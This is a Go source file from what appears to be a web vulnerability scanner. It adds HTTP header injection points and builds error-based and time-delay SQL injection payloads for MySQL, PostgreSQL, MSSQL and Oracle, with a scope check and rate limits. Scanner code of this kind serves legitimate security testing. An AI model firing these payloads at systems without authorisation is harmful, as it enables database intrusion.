package modules

import (
	"fmt"
	"net/url"
	"strings"

	"github.com/akha-security/akca/engine/internal/payloadgen"
	"github.com/akha-security/akca/engine/internal/reflection"
)

var sqliInjectableHeaders = []string{
	"User-Agent",
	"Referer",
	"X-Forwarded-For",
	"X-Real-IP",
}

func sqliHeaderRouteKey(rawURL, method string) string {
	method = strings.ToUpper(strings.TrimSpace(method))
	if method == "" {
		method = "GET"
	}
	u, err := url.Parse(strings.TrimSpace(rawURL))
	if err != nil {
		return method + "|" + strings.ToLower(strings.TrimSpace(rawURL))
	}
	path := u.EscapedPath()
	if path == "" {
		path = "/"
	}
	return method + "|" + strings.ToLower(u.Scheme) + "://" + strings.ToLower(u.Host) + path
}

func (r *Runner) SQLiHeaderTargets(targets []ScanTarget) []ScanTarget {
	return r.sqliHeaderTargets(targets)
}

func (r *Runner) sqliHeaderTargets(targets []ScanTarget) []ScanTarget {
	if len(targets) == 0 {
		return targets
	}
	out := make([]ScanTarget, 0, len(targets)+len(sqliInjectableHeaders)*4)
	out = append(out, targets...)

	existing := make(map[string]struct{})
	for _, t := range targets {
		if isHeaderLocation(t.Location) && strings.TrimSpace(t.Parameter) != "" {
			key := sqliHeaderRouteKey(t.EndpointURL, t.Method) + "|" + strings.ToLower(strings.TrimSpace(t.Parameter))
			existing[key] = struct{}{}
		}
	}

	maxRoutes := 25
	if r.cfg.ScanIntensity == "fast" || r.cfg.ScanIntensity == "stealth" {
		maxRoutes = 8
	}

	seenRoutes := make(map[string]struct{})
	addedRoutes := 0
	for _, t := range targets {
		if addedRoutes >= maxRoutes {
			break
		}
		if strings.TrimSpace(t.EndpointURL) == "" {
			continue
		}
		if r.scope != nil && !r.scope.IsInScope(t.EndpointURL) {
			continue
		}
		method := strings.ToUpper(strings.TrimSpace(t.Method))
		if method == "" {
			method = "GET"
		}
		routeKey := sqliHeaderRouteKey(t.EndpointURL, method)
		if _, seen := seenRoutes[routeKey]; seen {
			continue
		}
		seenRoutes[routeKey] = struct{}{}

		epProbe := ScanTarget{
			EndpointURL:      t.EndpointURL,
			Method:           method,
			ObservedResponse: t.ObservedResponse,
			RequestTemplate:  t.RequestTemplate,
			BodyTemplate:     t.BodyTemplate,
			Profile:          t.Profile,
		}
		if r.activeTargetReason("sqli", epProbe) != "" {
			continue
		}

		addedForRoute := false
		for _, hdr := range sqliInjectableHeaders {
			key := routeKey + "|" + strings.ToLower(hdr)
			if _, exists := existing[key]; exists {
				continue
			}
			existing[key] = struct{}{}
			addedForRoute = true
			out = append(out, ScanTarget{
				EndpointURL:      t.EndpointURL,
				Method:           method,
				Parameter:        hdr,
				Location:         "header",
				BodyTemplate:     t.BodyTemplate,
				ObservedResponse: t.ObservedResponse,
				RequestTemplate:  t.RequestTemplate,
				Profile: reflection.ReflectionProfile{
					ScanID:            r.scanID,
					EndpointURL:       t.EndpointURL,
					Method:            method,
					Parameter:         hdr,
					ParameterLocation: "header",
					ContentType:       t.Profile.ContentType,
				},
			})
		}
		if addedForRoute {
			addedRoutes++
		}
	}
	return out
}

func sqliHeaderErrorPayloads(nativeVal string) []payloadgen.Payload {
	prefix := nativeVal
	values := []struct {
		variant string
		value   string
	}{
		{"header_squote", prefix + "'"},
		{"header_dquote", prefix + `"`},
		{"header_error_convert", prefix + "' AND 1=CONVERT(INT,@@version)-- -"},
		{"header_error_extractvalue", prefix + "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))-- -"},
		{"header_error_cast", prefix + "' AND CAST((SELECT version()) AS INT)=1-- -"},
	}
	out := make([]payloadgen.Payload, 0, len(values))
	for _, v := range values {
		out = append(out, defaultPayload("sqli", v.variant, v.value, "sql_error"))
	}
	return out
}

func sqliHeaderTimingPayloads(nativeVal string, sleepSec int, dbHint string) []payloadgen.Payload {
	if sleepSec <= 0 {
		sleepSec = 5
	}
	prefix := nativeVal
	db := strings.ToLower(strings.TrimSpace(dbHint))
	var out []payloadgen.Payload
	add := func(variant, value, signal string) {
		out = append(out, payloadgen.Payload{
			Value:                value,
			VulnClass:            "sqli",
			Variant:              variant,
			ExpectedSignal:       signal,
			VerificationStrategy: "timing_differential",
		})
	}

	addMySQL := func() {
		add("header_mysql_xor_sleep", fmt.Sprintf("%s'XOR(if(now()=sysdate(),SLEEP(%d),0))XOR'Z", prefix, sleepSec), "timing_mysql")
		add("header_mysql_insert_sleep", fmt.Sprintf("%s'+(select*from(select(SLEEP(%d)))a)+'", prefix, sleepSec), "timing_mysql")
	}
	addPostgres := func() {
		add("header_pg_sleep", fmt.Sprintf("%s'||(SELECT pg_sleep(%d))||'", prefix, sleepSec), "timing_postgres")
	}
	addMSSQL := func() {
		add("header_mssql_waitfor", fmt.Sprintf("%s';WAITFOR DELAY '0:0:%d'--", prefix, sleepSec), "time_delay")
	}
	addOracle := func() {
		add("header_oracle_pipe", fmt.Sprintf("%s'||DBMS_PIPE.RECEIVE_MESSAGE('a',%d)||'", prefix, sleepSec), "timing_oracle_pipe")
	}

	switch {
	case strings.Contains(db, "mysql") || strings.Contains(db, "maria"):
		addMySQL()
	case strings.Contains(db, "postgres"):
		addPostgres()
	case strings.Contains(db, "mssql") || strings.Contains(db, "sql server"):
		addMSSQL()
	case strings.Contains(db, "oracle"):
		addOracle()
	default:
		addMySQL()
		addPostgres()
		addMSSQL()
	}
	return out
}
